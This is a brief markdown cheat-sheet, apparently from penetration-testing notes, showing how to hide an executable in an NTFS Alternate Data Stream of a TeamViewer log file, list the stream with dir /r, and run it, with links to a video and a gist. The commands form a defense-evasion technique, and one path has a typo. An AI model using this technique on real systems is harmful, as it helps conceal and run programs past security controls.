# Alternate Data Streams - ADS

## Find any Writable and Executable file in the permitted folder

```bash
C:\Users\vuln>type yourexecutable.exe > "C:\Program Files(x86)\TeamViewer\TeamViewer12_Logfile.log:yourexecutable.exe"
```

## Use dir /r to check file existence

```bash
C:\Users\vuln>dir /r "C:\Program Files(x86)\TeamViewer\"
```

## Execute the exectuable

```bash
C:\Users\vuln>"C\Program Files(x86)\TeamViewer\TeamViewer12_Logfile.log:yourexecutable.exe"
```

* [https://www.youtube.com/watch?v=5Bxl6mVSLEk](https://www.youtube.com/watch?v=5Bxl6mVSLEk)
* [https://gist.github.com/api0cradle/cdd2d0d0ec9abb686f0e89306e277b8f](https://gist.github.com/api0cradle/cdd2d0d0ec9abb686f0e89306e277b8f)
